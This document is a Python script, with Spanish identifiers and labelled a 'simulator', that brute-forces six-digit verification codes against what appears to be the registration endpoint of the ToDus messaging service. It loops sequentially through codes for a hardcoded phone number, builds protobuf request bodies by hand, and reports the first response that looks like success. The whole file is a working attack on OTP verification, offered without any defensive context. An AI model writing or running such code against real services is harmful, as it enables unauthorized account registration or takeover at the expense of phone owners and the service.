import http.client
import re

P = '5351891779'
T = 'x' * 150
HOST = 'auth.todus.cu'
PATH = '/v2/auth/users.register'
HEADERS = {
    'content-type': 'application/protobuf',
    'user-agent': 'ToDus 2.1.1 Auth',
}
TIMEOUT = 30

MAX_INTENTOS = 1000
LONGITUD = 6
INICIO = 0
FIN_ESPACIO = 999999

PATRON_VALIDO = re.compile(
    rb"(ok|valid|success|created|token|user|id)",
    re.IGNORECASE
)


def construir_body(code: str) -> bytes:
    return (
        bytes([10, 10]) + P.encode()
        + bytes([18, 0x96, 1]) + T.encode()
        + bytes([26, len(code)]) + code.encode()
    )


def intentar(code: str):
    d = construir_body(code)
    c = http.client.HTTPSConnection(HOST, timeout=TIMEOUT)
    try:
        c.request('POST', PATH, body=d, headers=HEADERS)
        r = c.getresponse()
        body = r.read()
        return r.status, body
    finally:
        c.close()


def es_valido(status: int, body: bytes) -> bool:
    if status not in (200, 201):
        return False
    return bool(PATRON_VALIDO.search(body))


def bucle_secuencial(tope=MAX_INTENTOS):
    for intento in range(1, tope + 1):
        numero = INICIO + (intento - 1)
        if numero > FIN_ESPACIO:
            print(f"[!] Espacio agotado en intento #{intento}.")
            return None, intento - 1

        code = f"{numero:0{LONGITUD}d}"

        try:
            status, body = intentar(code)
        except (OSError, http.client.HTTPException) as e:
            print(f"[{intento:04d}] {code} -> error: {e}")
            continue

        if es_valido(status, body):
            print(f"[✓] Código válido en intento #{intento}: {code}")
            print(f"    status={status}")
            print(f"    body[:800]={body[:800].decode('utf-8','replace')}")
            return code, intento

        if intento == 1 or intento % 100 == 0:
            print(f"[{intento:04d}] {code} -> status={status} "
                  f"body[:120]={body[:120].decode('utf-8','replace')!r}")

    print(f"\n[-] Tope alcanzado: {tope} intentos sin código válido.")
    print(f"    Último probado: {INICIO + tope - 1:06d}")
    return None, tope


def main():
    print("=== Simulador (datos exactos del snippet) ===\n")
    print(f"Host   : {HOST}{PATH}")
    print(f"Phone  : {P}")
    print(f"Token  : {T[:8]}... (len={len(T)})")
    print(f"Rango  : 000000 → {INICIO + MAX_INTENTOS - 1:06d}")
    print(f"Tope   : {MAX_INTENTOS} intentos\n")

    encontrado, intentos = bucle_secuencial(MAX_INTENTOS)

    print("\n--- Resumen ---")
    print(f"Intentos realizados : {intentos}")
    print(f"Código encontrado   : {encontrado or 'Ninguno'}")


if __name__ == "__main__":
    main()
